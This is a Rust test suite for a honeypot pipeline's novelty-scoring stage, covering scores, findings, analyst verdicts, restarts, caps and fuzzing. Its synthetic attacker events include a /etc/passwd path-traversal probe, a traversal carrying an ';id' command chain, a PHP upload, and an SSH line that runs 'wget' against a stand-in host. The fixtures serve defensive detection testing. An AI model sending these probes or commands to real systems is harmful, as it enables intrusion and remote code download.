//! The attached `novelty` stage: scores in the event, candidate findings, lane state across
//! checkpoints and kills, the shared baseline, caps, hostile input, configuration errors,
//! pass-through, and attribution feeding novelty.

use crate::stage_attribute_support as attr_support;
use crate::support;

use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

use attr_support::{attribute_config, findings_of, fixture, http, services, ssh_exec};
use proptest::prelude::*;
use rsh_core::{Event, Fidelity, ResponseSource, Severity};
use rsh_novelty::features::length::LengthBaselines;
use rsh_novelty::state::{Record, SourceView, StateCounters, StateSnapshot, TemplateView};
use rsh_novelty::{Millis, NoveltyState};
use rsh_store::actor_state::{CasActorStateStore, MemoryCasActorStateStore};
use rsh_workers::harness::{Harness, HarnessBuilder};
use rsh_workers::sinks::{MemoryDerivedStore, MemoryEventStore, MemoryPublisher};
use rsh_workers::stage::Services;
use rsh_workers::stages::novelty::{NoveltyVerdictStore, REVERTS_NAMESPACE, VERDICTS_NAMESPACE};
use rsh_workers::state::MemoryStateBackend;
use serde_json::json;

const UA: &str = "python-requests/2.31.0";
const PROBE: &str = "/remote/hostcheck_validate?file=../../../../../../etc/passwd%00";

fn novelty_config() -> serde_json::Value {
    json!({
        "markers_file": fixture("novelty", "illustrative-markers.yaml"),
        "profiles": { "fortinet-fortigate": { "edge_device": true, "pre_auth": true } },
    })
}

fn builder(novelty: serde_json::Value) -> HarnessBuilder {
    Harness::builder()
        .services(services())
        .stage_config("novelty", novelty)
}

/// An HTTP request answered by a twin (a miss), with no producer attribution.
fn missed(target: &str, sid: &str, ip: &str, decoy: &str, secs: i64, n: u64) -> Event {
    let mut ev = http(target, UA, sid, ip, decoy, secs, n);
    ev.rshoney.attribution = None;
    let r = ev.response_mut();
    r.source = Some(ResponseSource::Twin);
    r.fidelity = Some(Fidelity::Real);
    r.route = None;
    ev
}

/// An HTTP request answered by an exact replica route.
fn answered(target: &str, sid: &str, ip: &str, decoy: &str, secs: i64, n: u64) -> Event {
    let mut ev = http(target, UA, sid, ip, decoy, secs, n);
    ev.rshoney.attribution = None;
    let r = ev.response_mut();
    r.source = Some(ResponseSource::Replica);
    r.fidelity = Some(Fidelity::Exact);
    r.route = Some("GET /remote/login".into());
    ev
}

fn counter(h: &Harness, name: &str) -> u64 {
    h.metrics()
        .map(|m| m.stage_custom.get(&["novelty", name]))
        .unwrap_or(0)
}

fn stat(h: &Harness, stage: &str) -> (u64, u64) {
    let m = h.metrics().unwrap();
    let s = m.stage(stage);
    (
        s.panics.load(std::sync::atomic::Ordering::Relaxed),
        s.failures.load(std::sync::atomic::Ordering::Relaxed),
    )
}

fn novelty_of(h: &Harness, n: u64) -> Option<f64> {
    let id = format!("{n:032x}");
    h.stored_events()
        .into_iter()
        .find(|(_, e)| e.event.id.as_deref() == Some(id.as_str()))
        .and_then(|(_, e)| e.rshoney.novelty)
}

#[test]
fn spec_is_attached_and_ordered() {
    let spec = rsh_workers::stages::novelty::SPEC;
    assert_eq!(spec.name, "novelty");
    assert!(!spec.placeholder);
    assert_eq!(spec.produces, &["novelty"]);
    assert_eq!(spec.after, &["attribute"]);
    assert!(spec.needs.contains(&"attribution"));
    let plan = Harness::builder().pipeline_builder().plan().unwrap();
    let names = plan.stage_names();
    let pos = |n: &str| names.iter().position(|s| *s == n).unwrap();
    assert!(pos("attribute") < pos("novelty"));
    assert!(pos("novelty") < pos("sessionise"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn scores_requests_and_raises_a_candidate() {
    let env = support::test_env(21);
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    let mut h = builder(novelty_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    h.send_event(
        &answered("/remote/login", &sid, "203.0.113.30", &decoy, 1, 1),
        "farm-1",
    )
    .await
    .unwrap();
    h.send_event(&missed(PROBE, &sid, "203.0.113.30", &decoy, 2, 2), "farm-1")
        .await
        .unwrap();
    h.settle().await.unwrap();

    let schema = support::schema();
    for (_, ev) in h.stored_events() {
        let errs = support::schema_errors(&schema, &ev);
        assert!(errs.is_empty(), "{errs:?}");
        let n = ev.rshoney.novelty.unwrap();
        assert!((0.0..=1.0).contains(&n));
    }
    let benign = novelty_of(&h, 1).unwrap();
    let probe = novelty_of(&h, 2).unwrap();
    assert!(probe > benign, "probe {probe} benign {benign}");
    assert_ne!(
        benign, 0.07,
        "the producer's value is replaced by the stage's score"
    );

    let derived = h.derived();
    let f = findings_of(&derived, "novelty");
    assert_eq!(f.len(), 1, "{f:?}");
    let (key, kind, detail) = &f[0];
    assert_eq!(kind, "novelty_candidate");
    let probe_key = h
        .stored_events()
        .into_iter()
        .find(|(_, e)| e.event.id.as_deref() == Some(&format!("{:032x}", 2)))
        .unwrap()
        .0;
    assert!(
        key.starts_with(&format!("{probe_key}/novelty/finding/")),
        "{key}"
    );
    assert!((detail["normalised"].as_f64().unwrap() - probe).abs() < 1e-9);
    let signals: Vec<String> = detail["terms"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| {
            t["signal"]["signal"]
                .as_str()
                .unwrap_or_default()
                .to_owned()
        })
        .collect();
    for s in ["pre_auth", "edge_device", "miss", "no_signature", "feature"] {
        assert!(signals.iter().any(|x| x == s), "{s} not in {signals:?}");
    }
    // Evidence is offsets and labels only.
    let text = serde_json::to_string(detail).unwrap();
    assert!(!text.contains("etc/passwd"), "{text}");
    assert!(findings_of(&h.published(), "novelty").len() == 1);
    assert_eq!(counter(&h, "scored"), 2);
    assert_eq!(counter(&h, "findings"), 1);
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn attribution_feeds_novelty_in_one_pipeline() {
    let env = support::test_env(22);
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    let probe = || {
        let mut ev = missed(PROBE, &sid, "203.0.113.31", &decoy, 1, 1);
        ev.http
            .get_or_insert_with(Default::default)
            .request
            .get_or_insert_with(Default::default)
            .method = Some("POST".into());
        ev
    };
    // Without attribution.
    let mut h = builder(novelty_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    h.send_event(&probe(), "farm-1").await.unwrap();
    h.settle().await.unwrap();
    let alone = novelty_of(&h, 1).unwrap();
    h.finish().await.unwrap();
    // With the attribute stage matching the request.
    let mut h = builder(novelty_config())
        .stage_config("attribute", attribute_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    h.send_event(&probe(), "farm-1").await.unwrap();
    h.settle().await.unwrap();
    let ev = &h.stored_events()[0].1;
    let a = ev.rshoney.attribution.as_ref().unwrap();
    assert!(
        a.vuln
            .clone()
            .unwrap()
            .contains(&"CVE-2099-0101".to_owned())
    );
    let attributed = ev.rshoney.novelty.unwrap();
    assert!(
        attributed < alone,
        "a matched signature discounts novelty: {attributed} vs {alone}"
    );
    for (_, kind, detail) in findings_of(&h.derived(), "novelty") {
        let signals = detail["terms"].to_string();
        assert!(signals.contains("signature_discount"), "{kind}: {signals}");
    }
    h.finish().await.unwrap();
}

/// A baseline in which every template and source is common.
struct Common;

impl NoveltyState for Common {
    fn template(&self, _product: &str, _template: &str) -> TemplateView {
        TemplateView {
            count: 1_000_000,
            distinct_sources: 5_000,
            distinct_decoys: 500,
            first_seen: Some(Millis(1)),
            last_seen: Some(Millis(2)),
            max_score: 0.0,
            in_table: true,
        }
    }
    fn source(&self, _source: &str) -> SourceView {
        SourceView::default()
    }
    fn baselines(&self, _route: &str) -> LengthBaselines {
        LengthBaselines::new()
    }
    fn record(&mut self, _rec: &Record<'_>) {}
    fn note_score(&mut self, _product: &str, _template: &str, _score: f64) {}
    fn set_protected(&mut self, _product: &str, _template: &str, _protected: bool) {}
    fn counters(&self) -> StateCounters {
        StateCounters {
            templates: 1,
            ..StateCounters::default()
        }
    }
    fn snapshot(&self) -> StateSnapshot {
        rsh_novelty::MemoryState::new(Default::default()).snapshot()
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_shared_baseline_from_services_lowers_rarity() {
    let env = support::test_env(23);
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    let ev = missed(PROBE, &sid, "203.0.113.32", &decoy, 1, 1);
    let mut h = builder(novelty_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    h.send_event(&ev, "farm-1").await.unwrap();
    h.settle().await.unwrap();
    let rare = novelty_of(&h, 1).unwrap();
    h.finish().await.unwrap();

    let mut s: Services = services();
    s.insert(Arc::new(Common) as Arc<dyn NoveltyState + Sync>);
    let mut h = Harness::builder()
        .env(env.clone())
        .services(s)
        .stage_config("novelty", novelty_config())
        .start()
        .await
        .unwrap();
    h.send_event(&ev, "farm-1").await.unwrap();
    h.settle().await.unwrap();
    let common = novelty_of(&h, 1).unwrap();
    assert!(common < rare, "{common} vs {rare}");
    h.finish().await.unwrap();

    // The same baseline, as a file.
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("baseline.json");
    let snap = rsh_novelty::MemoryState::new(Default::default()).snapshot();
    std::fs::write(&p, serde_json::to_vec(&snap).unwrap()).unwrap();
    let mut cfg = novelty_config();
    cfg["baseline_file"] = json!(p);
    assert!(builder(cfg).pipeline_builder().check().is_ok());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn without_a_section_events_pass_through_unchanged() {
    let env = support::test_env(24);
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    let mut h = Harness::builder()
        .env(env.clone())
        .services(services())
        .start()
        .await
        .unwrap();
    let inputs: Vec<_> = support::samples()
        .into_iter()
        .enumerate()
        .map(|(i, e)| support::readdress(e, &sid, "203.0.113.33", &decoy, i as i64, i as u64))
        .collect();
    for ev in &inputs {
        h.send_event(ev, "farm-1").await.unwrap();
    }
    h.settle().await.unwrap();
    let stored = h.stored_events();
    assert!(!stored.is_empty());
    for (_, ev) in &stored {
        let src = inputs.iter().find(|i| i.event.id == ev.event.id).unwrap();
        assert_eq!(ev.rshoney.novelty, src.rshoney.novelty);
    }
    assert!(findings_of(&h.derived(), "novelty").is_empty());
    let m = h.metrics().unwrap();
    assert!(
        m.stage_custom
            .snapshot()
            .keys()
            .all(|k| k.first().map(String::as_str) != Some("novelty"))
    );
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn analyst_verdicts_are_applied_once_and_every_document_is_reached() {
    let env = support::test_env(29);
    let docs: Arc<dyn CasActorStateStore> = Arc::new(MemoryCasActorStateStore::new(env.clone()));
    let state = MemoryStateBackend::new();
    let mut config = novelty_config();
    config["verdicts"] = json!({
        // Two documents a poll, so that the verdict sorts behind the first page.
        "max_keys_per_poll": 2,
        "poll_interval_ms": 1000,
        "unknown_retry_secs": 30,
    });
    let harness = || {
        builder(config.clone())
            .env(env.clone())
            .state(state.clone())
            .services(services().with(NoveltyVerdictStore(docs.clone())))
            .configure(|c| c.lanes = 1)
    };
    let mut h = harness().start().await.unwrap();
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    h.send_event(
        &answered("/remote/login", &sid, "203.0.113.40", &decoy, 1, 1),
        "farm-1",
    )
    .await
    .unwrap();
    h.send_event(&missed(PROBE, &sid, "203.0.113.40", &decoy, 2, 2), "farm-1")
        .await
        .unwrap();
    h.settle().await.unwrap();
    let findings = findings_of(&h.derived(), "novelty");
    let candidate = findings[0].2["candidate"].as_str().unwrap().to_owned();

    let verdict = |id: &str, candidate: &str| {
        serde_json::to_vec(&json!({
            "id": id, "candidate": candidate, "analyst": "analyst-1",
            "at": 1_797_218_400_000_u64, "label": "dismissed",
        }))
        .unwrap()
    };
    for (key, value) in [
        ("a-junk", b"\xff{not json".to_vec()),
        ("b-misfiled", verdict("another-id", &candidate)),
        ("c-unknown", verdict("c-unknown", "no-such-candidate")),
        ("d-verdict", verdict("d-verdict", &candidate)),
    ] {
        docs.put(VERDICTS_NAMESPACE, key, value.into(), None)
            .await
            .unwrap();
    }
    let poll = async |h: &Harness| {
        env.advance(Duration::from_secs(2));
        h.tick().await.unwrap();
        h.checkpoint().await.unwrap();
    };
    for _ in 0..6 {
        poll(&h).await;
    }
    assert_eq!(counter(&h, "verdicts_applied"), 1);
    assert_eq!(counter(&h, "verdicts_malformed"), 2);
    assert_eq!(counter(&h, "verdicts_skipped"), 2);
    assert_eq!(counter(&h, "verdicts_not_held"), 0, "still waiting");
    env.advance(Duration::from_secs(30));
    for _ in 0..4 {
        poll(&h).await;
    }
    assert_eq!(counter(&h, "verdicts_not_held"), 1);
    assert_eq!(counter(&h, "verdicts_applied"), 1);
    assert_eq!(counter(&h, "verdicts_duplicate"), 0);
    h.finish().await.unwrap();

    // The settled keys come back with the engine that holds their effect: nothing is read,
    // applied or counted again.
    let h = harness().start().await.unwrap();
    for _ in 0..6 {
        poll(&h).await;
    }
    for name in [
        "verdicts_applied",
        "verdicts_skipped",
        "verdicts_duplicate",
        "verdicts_not_held",
        "verdicts_store_errors",
    ] {
        assert_eq!(counter(&h, name), 0, "{name}");
    }
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_revert_takes_a_verdict_back_once() {
    let env = support::test_env(31);
    let docs: Arc<dyn CasActorStateStore> = Arc::new(MemoryCasActorStateStore::new(env.clone()));
    let state = MemoryStateBackend::new();
    let mut config = novelty_config();
    config["verdicts"] = json!({ "poll_interval_ms": 1000, "unknown_retry_secs": 30 });
    let harness = || {
        builder(config.clone())
            .env(env.clone())
            .state(state.clone())
            .services(services().with(NoveltyVerdictStore(docs.clone())))
            .configure(|c| c.lanes = 1)
    };
    let mut h = harness().start().await.unwrap();
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    h.send_event(
        &answered("/remote/login", &sid, "203.0.113.41", &decoy, 1, 1),
        "farm-1",
    )
    .await
    .unwrap();
    h.send_event(&missed(PROBE, &sid, "203.0.113.41", &decoy, 2, 2), "farm-1")
        .await
        .unwrap();
    h.settle().await.unwrap();
    let findings = findings_of(&h.derived(), "novelty");
    let candidate = findings[0].2["candidate"].as_str().unwrap().to_owned();
    // `c1-<template>-<payload>`.
    assert_eq!(candidate.split('-').count(), 3, "{candidate}");

    let put = async |ns: &str, key: &str, value: serde_json::Value| {
        docs.put(ns, key, serde_json::to_vec(&value).unwrap().into(), None)
            .await
            .unwrap();
    };
    let poll = async |h: &Harness| {
        env.advance(Duration::from_secs(2));
        h.tick().await.unwrap();
        h.checkpoint().await.unwrap();
    };
    put(
        VERDICTS_NAMESPACE,
        "nvd_1",
        json!({
            "id": "nvd_1", "candidate": candidate, "analyst": "analyst-1",
            "at": 1_797_218_400_000_u64, "label": "dismissed",
        }),
    )
    .await;
    poll(&h).await;
    assert_eq!(counter(&h, "verdicts_applied"), 1);

    let revert = |verdict: &str| json!({ "verdict": verdict, "analyst": "analyst-1", "at": 1_797_218_500_000_u64 });
    put(REVERTS_NAMESPACE, "nvd_1", revert("nvd_1")).await;
    put(REVERTS_NAMESPACE, "nvd_absent", revert("nvd_absent")).await;
    put(REVERTS_NAMESPACE, "nvd_misfiled", revert("nvd_other")).await;
    for _ in 0..3 {
        poll(&h).await;
    }
    assert_eq!(counter(&h, "verdicts_reverted"), 1);
    assert_eq!(counter(&h, "verdicts_malformed"), 1);
    assert_eq!(counter(&h, "verdicts_not_held"), 0, "still waiting");
    env.advance(Duration::from_secs(30));
    poll(&h).await;
    assert_eq!(counter(&h, "verdicts_not_held"), 1);
    assert_eq!(counter(&h, "verdicts_reverted"), 1);
    h.finish().await.unwrap();

    // Nothing is taken back twice after a restart.
    let h = harness().start().await.unwrap();
    for _ in 0..3 {
        poll(&h).await;
    }
    for name in [
        "verdicts_applied",
        "verdicts_reverted",
        "verdicts_skipped",
        "verdicts_duplicate",
        "verdicts_not_held",
    ] {
        assert_eq!(counter(&h, name), 0, "{name}");
    }
    h.finish().await.unwrap();
}

#[test]
fn configuration_mistakes_fail_the_check() {
    assert!(builder(novelty_config()).pipeline_builder().check().is_ok());
    let dir = tempfile::tempdir().unwrap();
    let markers = std::fs::read_to_string(fixture("novelty", "illustrative-markers.yaml")).unwrap();
    let wrong_format = dir.path().join("format.yaml");
    std::fs::write(
        &wrong_format,
        markers.replace("rsh-novelty/markers", "something/else"),
    )
    .unwrap();
    let bad_regex = dir.path().join("regex.yaml");
    std::fs::write(
        &bad_regex,
        markers.replacen("\"regex\": \"", "\"regex\": \"(", 1),
    )
    .unwrap();
    let huge_scan = dir.path().join("scan.yaml");
    std::fs::write(
        &huge_scan,
        markers.replace(
            "\"max_total_scan\": 1048576",
            "\"max_total_scan\": 999999999999",
        ),
    )
    .unwrap();
    let garbage = dir.path().join("baseline.json");
    std::fs::write(&garbage, b"{ not json").unwrap();
    let with = |k: &str, v: serde_json::Value| {
        let mut c = novelty_config();
        c[k] = v;
        c
    };
    let cases = [
        with("unknown", json!(1)),
        with("markers_file", json!(wrong_format)),
        with("markers_file", json!(bad_regex)),
        with("markers_file", json!(huge_scan)),
        with(
            "markers_file",
            json!("/nonexistent/rsh-workers-novelty.yaml"),
        ),
        with("baseline_file", json!(garbage)),
        with("max_raw_bytes", json!(0)),
        with("engine", json!({ "queue": { "cluster_similarity": 3.0 } })),
        with(
            "findings",
            json!({ "severity": { "high_at": 0.2, "medium_at": 0.9 } }),
        ),
        with("profiles", json!({ "x": { "edge": true } })),
    ];
    for cfg in cases {
        let err = builder(cfg.clone()).pipeline_builder().check().err();
        let msg = err
            .map(|e| e.to_string())
            .unwrap_or_else(|| panic!("{cfg} was accepted"));
        assert!(msg.contains("novelty"), "{msg}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_restored_lane_rescores_identically() {
    let env = support::test_env(25);
    let decoy = support::decoy_id(&env);
    let mut evs = Vec::new();
    for i in 0..12u64 {
        let sid = support::session_id(&env);
        let ip = format!("203.0.113.{}", 40 + i % 3);
        let t = if i % 2 == 0 {
            PROBE.to_owned()
        } else {
            format!("/remote/fgt_lang?lang=../../../{i}")
        };
        evs.push(missed(&t, &sid, &ip, &decoy, i as i64 * 3, i + 1));
    }
    let mut h = builder(novelty_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    for ev in &evs {
        h.send_event(ev, "farm-1").await.unwrap();
    }
    h.settle().await.unwrap();
    let mut reference = h.stored_events();
    let reference_f = findings_of(&h.derived(), "novelty");
    assert!(!reference_f.is_empty());
    h.finish().await.unwrap();

    let state = MemoryStateBackend::new();
    let (events, derived, published) = (
        MemoryEventStore::new(10_000),
        MemoryDerivedStore::new(10_000),
        MemoryPublisher::new(10_000),
    );
    let run = || {
        builder(novelty_config())
            .env(env.clone())
            .state(state.clone())
            .sinks(events.clone(), derived.clone(), published.clone())
    };
    for part in [&evs[..5], &evs[5..9], &evs[9..]] {
        let mut h = run().start().await.unwrap();
        for ev in part {
            h.send_event(ev, "farm-1").await.unwrap();
        }
        h.settle().await.unwrap();
        h.finish().await.unwrap();
    }
    let mut restarted = events.records();
    reference.sort_by(|a, b| a.0.cmp(&b.0));
    restarted.sort_by(|a, b| a.0.cmp(&b.0));
    assert_eq!(restarted, reference);
    assert_eq!(findings_of(&derived.records(), "novelty"), reference_f);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn kill_and_restart_give_the_same_keys_and_records() {
    let env = support::test_env(26);
    let decoys = [support::decoy_id(&env), support::decoy_id(&env)];
    let mut msgs = Vec::new();
    let mut n = 0u64;
    for s in 0..20usize {
        let sid = support::session_id(&env);
        let ip = format!("203.0.113.{}", 50 + s % 6);
        let d = &decoys[s % 2];
        // Matched by an attribution rule (discounted), answered, a sequence, and one probe
        // no rule matches. That probe carries a traversal and a command chain, so it is
        // novel on its own: the attribute stage classifies each session from its own feature
        // tracker, these sessions come out as exploit sprayers (no source-class bonus), and
        // a traversal alone stays under the queue threshold.
        let targets = [
            PROBE.to_owned(),
            "/remote/login".to_owned(),
            format!("/eg-api/upload?name=a{s}.php"),
            "/eg-uploads/a.php".to_owned(),
            format!("/remote/fgt_lang?lang=../../../../{s};id"),
        ];
        for (j, t) in targets.iter().enumerate() {
            n += 1;
            let ev = if j == 1 {
                answered(t, &sid, &ip, d, (s * 9 + j) as i64, n)
            } else {
                missed(t, &sid, &ip, d, (s * 9 + j) as i64, n)
            };
            msgs.push(serde_json::to_vec(&ev).unwrap());
        }
        n += 1;
        let ev = ssh_exec(
            "uname -a; wget http://198.51.100.9/x",
            &sid,
            &ip,
            d,
            (s * 9 + 6) as i64,
            n,
        );
        msgs.push(serde_json::to_vec(&ev).unwrap());
    }
    let setup: attr_support::Setup = Arc::new(|| {
        let mut m = BTreeMap::new();
        m.insert("attribute".to_owned(), attribute_config());
        m.insert("novelty".to_owned(), novelty_config());
        (m, services())
    });
    let reference =
        attr_support::kill_restart_matches_reference(&msgs, setup, 3, &["novelty"]).await;
    let f = findings_of(&reference.derived.records(), "novelty");
    assert!(!f.is_empty());
    assert!(
        reference
            .events
            .records()
            .iter()
            .all(|(_, e)| e.rshoney.novelty.is_some_and(|n| (0.0..=1.0).contains(&n)))
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn caps_bound_the_lane_under_a_flood() {
    let env = support::test_env(27);
    let decoy = support::decoy_id(&env);
    let mut cfg = novelty_config();
    cfg["engine"] = json!({
        "state": { "max_templates": 4, "max_sources": 3, "max_routes": 2, "max_share_per_source": 1.0 },
        "queue": { "max_candidates": 2 },
    });
    cfg["max_raw_bytes"] = json!(200);
    let mut h = builder(cfg)
        .env(env.clone())
        .configure(|c| c.lanes = 1)
        .start()
        .await
        .unwrap();
    let words = [
        "alpha", "bravo", "charlie", "delta", "echo", "foxtrot", "golf", "hotel",
    ];
    for i in 0..40u64 {
        let sid = support::session_id(&env);
        let ip = format!("203.0.113.{}", 100 + i);
        let w = words[(i % 8) as usize];
        let t = format!(
            "/{w}/{w}-x/{w}.cgi?{w}=../../../../etc/{w}%00&pad={}",
            "A".repeat(300)
        );
        h.send_event(&missed(&t, &sid, &ip, &decoy, i as i64, i + 1), "farm-1")
            .await
            .unwrap();
    }
    h.settle().await.unwrap();
    assert_eq!(counter(&h, "scored"), 40);
    assert_eq!(counter(&h, "raw_truncated"), 40);
    assert!(
        counter(&h, "sources_evicted") >= 37,
        "{}",
        counter(&h, "sources_evicted")
    );
    assert!(counter(&h, "templates_evicted") >= 1);
    assert!(counter(&h, "candidates_evicted") >= 1);
    assert_eq!(stat(&h, "novelty"), (0, 0));
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn no_secret_reaches_findings_events_or_metrics() {
    let env = support::test_env(28);
    let sid = support::session_id(&env);
    let decoy = support::decoy_id(&env);
    let mut h = builder(novelty_config())
        .stage_config("attribute", attribute_config())
        .env(env.clone())
        .start()
        .await
        .unwrap();
    let ip = "203.0.113.60";
    h.send_event(
        &attr_support::credential("admin", support::SAMPLE_PASSWORD, &sid, ip, &decoy, 1, 1),
        "farm-1",
    )
    .await
    .unwrap();
    h.send_event(&missed(PROBE, &sid, ip, &decoy, 2, 2), "farm-1")
        .await
        .unwrap();
    h.settle().await.unwrap();
    let secret = support::SAMPLE_PASSWORD.as_bytes();
    for (_, ev) in h.stored_events() {
        assert!(!support::contains(
            &serde_json::to_vec(&ev).unwrap(),
            secret
        ));
    }
    for (_, d) in h.derived() {
        assert!(!support::contains(&serde_json::to_vec(&d).unwrap(), secret));
    }
    let rendered = h.metrics().unwrap().render();
    assert!(!support::contains(rendered.as_bytes(), secret));
    h.finish().await.unwrap();
}

fn runtime() -> tokio::runtime::Runtime {
    tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .unwrap()
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 12, ..ProptestConfig::default() })]

    #[test]
    fn hostile_content_never_panics(
        targets in prop::collection::vec(".{0,400}", 1..6),
        headers in prop::collection::vec((".{0,30}", ".{0,300}"), 0..12),
        lines in prop::collection::vec((".{0,12}", ".{0,12}", ".{0,200}"), 0..3),
        version in ".{0,12}",
        profile in ".{0,40}",
        raw in prop::collection::vec(any::<u8>(), 0..512),
    ) {
        runtime().block_on(async {
            let env = support::test_env(29);
            let decoy = support::decoy_id(&env);
            let sid = support::session_id(&env);
            let mut h = builder(novelty_config())
                .stage_config("attribute", attribute_config())
                .env(env.clone())
                .start()
                .await
                .unwrap();
            let mut n = 0u64;
            for (i, t) in targets.iter().enumerate() {
                n += 1;
                let mut ev = missed(t, &sid, "203.0.113.61", &decoy, i as i64, n);
                let d = ev.rshoney.http.get_or_insert_with(Default::default);
                let hs = d.request_headers.get_or_insert_with(Vec::new);
                for (name, value) in &headers {
                    hs.push(rsh_core::event::HeaderField {
                        name: Some(name.clone()),
                        value: Some(value.clone()),
                        ..Default::default()
                    });
                }
                d.raw_target = Some(t.clone());
                ev.http.get_or_insert_with(Default::default).version = Some(version.clone());
                ev.decoy_mut().profile = Some(profile.clone());
                h.send_event(&ev, "farm-1").await.unwrap();
            }
            for (i, (proto, verb, arg)) in lines.iter().enumerate() {
                n += 1;
                let mut ev = support::readdress(
                    support::sample(rsh_core::Dataset::Line),
                    &sid,
                    "203.0.113.61",
                    &decoy,
                    20 + i as i64,
                    n,
                );
                if let Some(l) = ev.rshoney.line.as_mut() {
                    l.protocol = Some(proto.clone());
                    l.verb = Some(verb.clone());
                    l.argument = Some(arg.clone());
                    l.raw = None;
                }
                h.send_event(&ev, "farm-1").await.unwrap();
            }
            h.send_raw(raw.clone(), "farm-1").await.unwrap();
            h.settle().await.unwrap();
            assert_eq!(stat(&h, "novelty"), (0, 0));
            assert_eq!(stat(&h, "attribute"), (0, 0));
            h.finish().await.unwrap();
        });
    }
}

#[test]
fn the_fixture_starts_unverified() {
    let text = std::fs::read_to_string(fixture("novelty", "illustrative-markers.yaml")).unwrap();
    assert!(text.starts_with("# UNVERIFIED — not captured from a reference system"));
    let _ = Severity::High;
}
